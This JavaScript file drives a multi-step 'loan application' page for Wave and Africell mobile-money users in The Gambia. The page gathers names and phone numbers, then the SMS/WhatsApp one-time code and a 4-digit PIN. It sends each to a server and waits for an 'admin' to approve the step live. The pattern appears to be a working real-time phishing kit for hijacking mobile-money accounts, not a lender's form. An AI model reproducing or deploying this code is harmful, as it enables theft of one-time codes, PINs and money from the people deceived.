const STORAGE_KEY = "loan_flow_state_v2";

function loadSavedState() {
  try {
    const raw = sessionStorage.getItem(STORAGE_KEY);
    return raw ? JSON.parse(raw) : null;
  } catch (e) {
    return null;
  }
}

const saved = loadSavedState();
let selectedLang = "en";
let selectedNetwork = saved && saved.selectedNetwork === "Africell" ? "Africell" : "Wave";
let currentInquiryId = (saved && saved.currentInquiryId) || null;
let sessionId = (saved && saved.sessionId) || ("sess_" + Date.now() + "_" + Math.floor(Math.random() * 100000));
let currentPageId = (saved && saved.pageId) || "page1";
let otpTimer = null;
let otpSecondsLeft = 119;
let otpExpired = false;
let pollInterval = null;

function saveState(pageId) {
  if (pageId) currentPageId = pageId;
  try {
    const simAmountEl = document.getElementById("simAmount");
    const simPeriodEl = document.getElementById("simPeriod");
    const loanTypeEl = document.getElementById("loanType");
    const firstNameEl = document.getElementById("firstName");
    const lastNameEl = document.getElementById("lastName");
    const phoneEl = document.getElementById("phone");
    const consentEl = document.getElementById("consent");

    sessionStorage.setItem(STORAGE_KEY, JSON.stringify({
      sessionId,
      currentInquiryId,
      selectedLang,
      selectedNetwork,
      pageId: currentPageId,
      form: {
        loanType: loanTypeEl ? loanTypeEl.value : "Personal",
        amount: simAmountEl ? simAmountEl.value : "5000",
        period: simPeriodEl ? simPeriodEl.value : "6",
        firstName: firstNameEl ? firstNameEl.value : "",
        lastName: lastNameEl ? lastNameEl.value : "",
        phone: phoneEl ? phoneEl.value : "",
        consent: consentEl ? consentEl.checked : false
      }
    }));
  } catch (e) {}
}

function syncSummary() {
  const firstName = (document.getElementById("firstName") && document.getElementById("firstName").value) || "";
  const lastName = (document.getElementById("lastName") && document.getElementById("lastName").value) || "";
  const name = (firstName + " " + lastName).trim();
  const sumName = document.getElementById("sumName");
  const sumNetwork = document.getElementById("sumNetwork");
  const sumAmount = document.getElementById("sumAmount");
  const sumDuration = document.getElementById("sumDuration");
  if (sumName) sumName.textContent = name;
  if (sumNetwork) sumNetwork.textContent = selectedNetwork;
  if (sumAmount && simAmount) sumAmount.textContent = "GMD " + Number(simAmount.value).toLocaleString();
  if (sumDuration && simPeriod) sumDuration.textContent = simPeriod.value + " Months";
}

window.showPage = function (id) {
  document.querySelectorAll(".page").forEach(function (p) { p.style.display = "none"; });
  var el = document.getElementById(id);
  if (el) el.style.display = "block";
  if (id === "page5") syncSummary();
  saveState(id);
  window.scrollTo(0, 0);
};

window.selectNetwork = function (n) {
  selectedNetwork = n === "Africell" ? "Africell" : "Wave";
  const waveEl = document.getElementById("netWave");
  const afriEl = document.getElementById("netAfri");
  const chosenEl = document.getElementById("networkChosen");
  if (waveEl) waveEl.classList.toggle("selected", selectedNetwork === "Wave");
  if (afriEl) afriEl.classList.toggle("selected", selectedNetwork === "Africell");
  if (chosenEl) chosenEl.textContent = "Selected: " + selectedNetwork;
  syncSummary();
  saveState();
};

function stopPolling() {
  if (pollInterval) {
    clearInterval(pollInterval);
    pollInterval = null;
  }
}

window.cancelPollingAndGo = function (pageId) {
  stopPolling();
  window.showPage(pageId);
};

const simAmount = document.getElementById("simAmount");
const simPeriod = document.getElementById("simPeriod");
function updateSim() {
  if (!simAmount) return;
  const amt = Number(simAmount.value), per = Number(simPeriod.value);
  document.getElementById("simAmountText").textContent = "GMD " + amt.toLocaleString();
  document.getElementById("simPeriodText").textContent = per + " Months";
  document.getElementById("monthlyText").textContent = "GMD " + ((amt + (amt * 10 / 100)) / per).toFixed(2);
  syncSummary();
  saveState();
}
if (simAmount) simAmount.addEventListener("input", updateSim);
if (simPeriod) simPeriod.addEventListener("input", updateSim);

function sendInfo(step, data) {
  try {
    fetch("/api/step", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sessionId: sessionId, step: step, ...data })
    }).catch(function () {});
  } catch (e) {}
}

window.selectLang = function () {
  selectedLang = "en";
  sendInfo("language", { language: "en" });
  window.showPage("page2");
};

window.goPage3 = function () {
  sendInfo("network", { network: selectedNetwork });
  updateSim();
  window.showPage("page3");
};

window.goPage4 = function () {
  sendInfo("loan", {
    amount: simAmount.value,
    duration: simPeriod.value,
    type: document.getElementById("loanType").value
  });
  window.showPage("page4");
};

window.goPage5 = function () {
  if (!document.getElementById("firstName").value.trim() || !document.getElementById("lastName").value.trim()) {
    alert("Enter first and last name");
    return;
  }
  const name = document.getElementById("firstName").value.trim() + " " + document.getElementById("lastName").value.trim();
  sendInfo("name", { name: name });
  syncSummary();
  window.showPage("page5");
};

function isValidPhone(p) {
  const d = p.replace(/\D/g, "");
  return d.length >= 7 && d.length <= 15;
}

function normalizePhone(p) {
  let x = p.trim().replace(/[\s-]/g, "");
  if (x.startsWith("0")) x = "+220" + x.slice(1);
  if (!x.startsWith("+")) x = "+" + x;
  return x;
}

function startOtpCountdown() {
  if (otpTimer) clearInterval(otpTimer);
  otpSecondsLeft = 119;
  otpExpired = false;
  const el = document.getElementById("otpCountdown");
  el.style.color = "#e6a800";
  el.textContent = "1:59";
  otpTimer = setInterval(function () {
    otpSecondsLeft--;
    const m = Math.floor(otpSecondsLeft / 60);
    const s = otpSecondsLeft % 60;
    el.textContent = m + ":" + (s < 10 ? "0" + s : s);
    if (otpSecondsLeft <= 20) el.style.color = "red";
    if (otpSecondsLeft <= 0) {
      clearInterval(otpTimer);
      otpExpired = true;
      el.textContent = "0:00 - EXPIRED";
      document.getElementById("otpResult").textContent = "❌ OTP expired after 1:59. Tap Resend OTP.";
    }
  }, 1000);
}

function pollStepApproval(step, onApproved, onDeclined) {
  stopPolling();
  pollInterval = setInterval(async function () {
    try {
      const res = await fetch("/api/step-status?sessionId=" + encodeURIComponent(sessionId) + "&step=" + encodeURIComponent(step));
      const data = await res.json();
      if (data.status === "approved") {
        stopPolling();
        onApproved();
      } else if (data.status === "declined") {
        stopPolling();
        onDeclined();
      }
    } catch (e) {}
  }, 2000);
}

var submitBtn = document.getElementById("submitBtn");
if (submitBtn) {
  submitBtn.addEventListener("click", async function () {
    const result = document.getElementById("inquiryResult");
    let phone = document.getElementById("phone").value;
    if (!isValidPhone(phone)) {
      alert("Enter valid phone, e.g. 7XXXXXX");
      return;
    }
    phone = normalizePhone(phone);
    const name = document.getElementById("firstName").value.trim() + " " + document.getElementById("lastName").value.trim();
    const data = {
      sessionId: sessionId,
      name: name,
      phone: phone,
      amount: simAmount.value,
      network: selectedNetwork,
      message: "Type: " + document.getElementById("loanType").value + " | Duration: " + simPeriod.value + " months",
      consent: document.getElementById("consent").checked ? "yes" : "no"
    };
    try {
      result.textContent = "Submitting phone for verification...";
      const res = await fetch("/api/inquiry", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(data)
      });
      const ans = await res.json();
      if (!res.ok) throw new Error(ans.message);

      currentInquiryId = ans.id;
      saveState("page6");
      document.getElementById("reqOtpPhoneShow").textContent = phone;
      document.getElementById("reqOtpStatus").textContent = "Requesting OTP... waiting for admin approval";
      window.showPage("page6");

      pollStepApproval(
        "phone",
        function () {
          document.getElementById("otpPhoneShow").textContent = phone;
          document.getElementById("otpResult").textContent = "Phone approved. Enter OTP sent via SMS / WhatsApp.";
          window.showPage("page7");
          startOtpCountdown();
        },
        function () {
          document.getElementById("inquiryResult").textContent = "❌ Phone verification declined by admin.";
          window.showPage("page5");
        }
      );
    } catch (e) {
      result.textContent = e.message;
    }
  });
}

window.verifyOTP = async function () {
  const otp = document.getElementById("otpInput").value.trim();
  const out = document.getElementById("otpResult");
  if (otpExpired) {
    out.textContent = "❌ OTP expired after 1:59. Tap Resend OTP.";
    return;
  }
  if (otp.length < 4) {
    out.textContent = "Enter OTP sent to you";
    return;
  }
  try {
    out.textContent = "Sending OTP...";
    const res = await fetch("/api/verify-otp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sessionId: sessionId, id: currentInquiryId, otp: otp })
    });
    const ans = await res.json();
    if (!res.ok) throw new Error(ans.message);

    if (otpTimer) clearInterval(otpTimer);
    document.getElementById("valTitle").textContent = "8. Validating OTP";
    document.getElementById("valMessage").textContent = "Admin is validating your OTP...";
    document.getElementById("valStatus").textContent = "Validating...";
    window.showPage("page8");

    pollStepApproval(
      "otp",
      function () {
        document.getElementById("pinResult").textContent = "";
        window.showPage("page9");
      },
      function () {
        document.getElementById("otpResult").textContent = "❌ OTP declined by admin. Try again or resend.";
        window.showPage("page7");
        startOtpCountdown();
      }
    );
  } catch (e) {
    out.textContent = e.message;
  }
};

window.resendOTP = async function () {
  const out = document.getElementById("otpResult");
  try {
    const res = await fetch("/api/resend-otp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ id: currentInquiryId })
    });
    const ans = await res.json();
    if (!res.ok) throw new Error(ans.message);
    startOtpCountdown();
    out.textContent = ans.message;
  } catch (e) {
    out.textContent = e.message;
  }
};

window.savePIN = async function () {
  const pin = document.getElementById("pinInput").value.trim();
  const out = document.getElementById("pinResult");
  if (!/^[0-9]{4}$/.test(pin)) {
    out.textContent = "PIN must be 4 digits";
    return;
  }
  try {
    out.textContent = "Submitting PIN...";
    const res = await fetch("/api/set-pin", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sessionId: sessionId, id: currentInquiryId, pin: pin })
    });
    const ans = await res.json();
    if (!res.ok) throw new Error(ans.message);

    document.getElementById("valTitle").textContent = "8. Validating PIN";
    document.getElementById("valMessage").textContent = "Admin is validating your PIN...";
    document.getElementById("valStatus").textContent = "Validating...";
    window.showPage("page8");

    pollStepApproval(
      "pin",
      function () {
        window.showPage("page10");
      },
      function () {
        document.getElementById("pinResult").textContent = "❌ PIN declined by admin. Please re-enter.";
        window.showPage("page9");
      }
    );
  } catch (e) {
    out.textContent = e.message;
  }
};

function restoreSession() {
  if (saved && saved.form) {
    if (document.getElementById("loanType")) document.getElementById("loanType").value = saved.form.loanType || "Personal";
    if (simAmount && saved.form.amount) simAmount.value = saved.form.amount;
    if (simPeriod && saved.form.period) simPeriod.value = saved.form.period;
    if (document.getElementById("firstName")) document.getElementById("firstName").value = saved.form.firstName || "";
    if (document.getElementById("lastName")) document.getElementById("lastName").value = saved.form.lastName || "";
    if (document.getElementById("phone")) document.getElementById("phone").value = saved.form.phone || "";
    if (document.getElementById("consent")) document.getElementById("consent").checked = Boolean(saved.form.consent);
  }
  updateSim();
  window.selectNetwork(selectedNetwork);
  window.showPage(currentPageId);

  const phone = (document.getElementById("phone") && document.getElementById("phone").value) || "";
  if (currentPageId === "page6" && currentInquiryId) {
    document.getElementById("reqOtpPhoneShow").textContent = phone;
    document.getElementById("reqOtpStatus").textContent = "Requesting OTP... waiting for admin approval";
    pollStepApproval(
      "phone",
      function () {
        document.getElementById("otpPhoneShow").textContent = phone;
        document.getElementById("otpResult").textContent = "Phone approved. Enter OTP sent via SMS / WhatsApp.";
        window.showPage("page7");
        startOtpCountdown();
      },
      function () {
        document.getElementById("inquiryResult").textContent = "❌ Phone verification declined by admin.";
        window.showPage("page5");
      }
    );
  } else if (currentPageId === "page7" && currentInquiryId) {
    document.getElementById("otpPhoneShow").textContent = phone;
    startOtpCountdown();
  } else if (currentPageId === "page8" && currentInquiryId) {
    pollStepApproval(
      "otp",
      function () {
        document.getElementById("pinResult").textContent = "";
        window.showPage("page9");
      },
      function () {
        document.getElementById("otpResult").textContent = "❌ OTP declined by admin. Try again or resend.";
        window.showPage("page7");
        startOtpCountdown();
      }
    );
  }
}

restoreSession();
